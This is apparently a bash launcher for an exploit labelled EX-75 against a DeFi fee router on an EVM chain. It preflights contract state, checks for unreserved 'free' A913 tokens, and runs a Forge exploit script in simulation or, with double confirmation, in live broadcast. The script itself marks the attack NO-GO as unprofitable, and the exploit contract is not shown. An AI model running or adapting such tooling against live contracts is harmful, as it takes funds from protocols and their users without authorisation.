#!/usr/bin/env bash
# EX-75 Peeps fee-router free A913 attribution (Robinhood Chain, chainId 4663).
# VERDICT: NO-GO (A913 is an illiquid 18-dec symbol-clone, NOT canonical 6-dec USDG; net ~-$0.47).
# Default: preflight + dry-run simulation (no broadcast).
# Broadcast requires BOTH: --broadcast AND CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX75.
set -euo pipefail
cd "$(dirname "$0")"
MODE="dry-run"
if [ "${1:-}" = "--broadcast" ]; then MODE="broadcast"; fi
if [ "${1:-}" != "" ] && [ "${1:-}" != "--broadcast" ]; then echo "usage: $0 [--broadcast]"; exit 2; fi

: "${RPC_URL:?set RPC_URL (Robinhood Chain chain id 4663 RPC)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never echo or store)}"
MIN_CLAIM="${MIN_CLAIM:-500000000000000000}"

FEE_ROUTER=0xd72999F9feC33cDC16BcA790ED5C66026Dc81B1D
HUB=0x3530B6258979E648bC54DE131cdf49D4487B9735
FACTORY3=0x84A9Ac2A545B72efed12CD8E8EaB647Af0e3f303
ROUTER3=0x7aFbda8014507beF89385a61B2a81B8874FCE579
A913=0xA913C4C2F28AA7b0B15A7C6008a6e19Ff8Bf85c0
CANON_USDG6=0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168

CHAIN_ID=$(cast chain-id --rpc-url "$RPC_URL")
[ "$CHAIN_ID" = "4663" ] || { echo "ABORT: chain id $CHAIN_ID != 4663"; exit 1; }
SENDER=$(cast wallet address --private-key "$PRIVATE_KEY")
BLOCK=$(cast block-number --rpc-url "$RPC_URL")

CODE=$(cast code "$FEE_ROUTER" --rpc-url "$RPC_URL")
[ "${#CODE}" -gt 2 ] || { echo "ABORT: fee router has no code"; exit 1; }

BAL=$(cast call "$A913" "balanceOf(address)(uint256)" "$FEE_ROUTER" --rpc-url "$RPC_URL" | awk '{print $1}')
RESERVED=$(cast call "$FEE_ROUTER" "reserved(address)(uint256)" "$A913" --rpc-url "$RPC_URL" | awk '{print $1}')
CANON_BAL=$(cast call "$CANON_USDG6" "balanceOf(address)(uint256)" "$FEE_ROUTER" --rpc-url "$RPC_URL" | awk '{print $1}')
DECIMALS=$(cast call "$A913" "decimals()(uint8)" --rpc-url "$RPC_URL" | awk '{print $1}')
CREATION_FEE=$(cast call "$FACTORY3" "creationFee()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
PAUSED=$(cast call "$FACTORY3" "pauseCreates()(bool)" --rpc-url "$RPC_URL" | awk '{print $1}')
F3_FR=$(cast call "$FACTORY3" "feeRouter()(address)" --rpc-url "$RPC_URL" | awk '{print $1}')
HUB_FR=$(cast call "$HUB" "feeRouter()(address)" --rpc-url "$RPC_URL" | awk '{print $1}')
IS_PLAN=$(cast call "$HUB" "planFactory(address)(bool)" "$FACTORY3" --rpc-url "$RPC_URL" | awk '{print $1}')
ROUTER_FACTORY=$(cast call "$ROUTER3" "factory()(address)" --rpc-url "$RPC_URL" | awk '{print $1}')
SENDER_ETH=$(cast balance "$SENDER" --rpc-url "$RPC_URL")

FREE=0
if [ "$BAL" -gt "$RESERVED" ]; then FREE=$((BAL - RESERVED)); fi

echo "PREFLIGHT chain=$CHAIN_ID block=$BLOCK sender=$SENDER"
echo "PREFLIGHT feeRouter=$FEE_ROUTER A913=$A913 decimals=$DECIMALS bal=$BAL reserved=$RESERVED free=$FREE canonicalUSDG6_bal=$CANON_BAL"
echo "PREFLIGHT factory3=$FACTORY3 creationFee=$CREATION_FEE pauseCreates=$PAUSED feeRouter=$F3_FR hubFeeRouter=$HUB_FR planFactory=$IS_PLAN routerFactory=$ROUTER_FACTORY"
echo "PREFLIGHT senderEth=$SENDER_ETH minClaim=$MIN_CLAIM"

[ "$DECIMALS" = "18" ] || { echo "ABORT: A913 decimals != 18"; exit 1; }
[ "$FREE" -ge 3000000000000000000 ] || { echo "ABORT: free A913 balance $FREE < 3e18"; exit 1; }
[ "$CREATION_FEE" = "250000000000000" ] || { echo "ABORT: creationFee $CREATION_FEE != 0.00025 ETH"; exit 1; }
[ "$PAUSED" = "false" ] || { echo "ABORT: pauseCreates=true"; exit 1; }
[ "$IS_PLAN" = "true" ] || { echo "ABORT: V3 factory not planFactory on hub"; exit 1; }
[ "$F3_FR" = "$HUB" ] || { echo "ABORT: V3 factory feeRouter != hub"; exit 1; }
[ "$HUB_FR" = "$FEE_ROUTER" ] || { echo "ABORT: hub feeRouter != target"; exit 1; }
[ "$ROUTER_FACTORY" = "$FACTORY3" ] || { echo "ABORT: router factory != V3 factory"; exit 1; }
[ "$SENDER_ETH" -ge 350000000000000 ] || { echo "ABORT: sender needs >=0.00035 ETH for 0.00025 fee + gas (has $SENDER_ETH wei)"; exit 1; }

cat <<'WARN'
WARNING (NO-GO): A913 (0xA913..., 18 dec) is NOT canonical USDG6 (0x5fc536..., 6 dec).
Live DEX/V4 price is ~$0.0017 or lower; 0.5 A913 is worth < $0.001 vs $0.3699 creation fee + ~$0.099 gas.
Expected net is about -$0.468 on-chain (and worse after bridge). Broadcasting is a deliberate loss.
WARN

if [ "$MODE" = "broadcast" ]; then
  [ "${CONFIRM_BROADCAST:-NO}" = "YES_I_UNDERSTAND_EX75" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX75"; exit 1; }
  PRIVATE_RPC_URL="${PRIVATE_RPC_URL:-$RPC_URL}"
  echo "BROADCASTING via $PRIVATE_RPC_URL (Robinhood has no public mempool; sequencer FIFO). This tx sequence is expected to LOSE money."
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --rpc-url "$PRIVATE_RPC_URL" --sender "$SENDER" --broadcast -vvvv
else
  echo "DRY-RUN (no broadcast). Forge simulation on fork:"
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --sender "$SENDER" -vvvv
fi
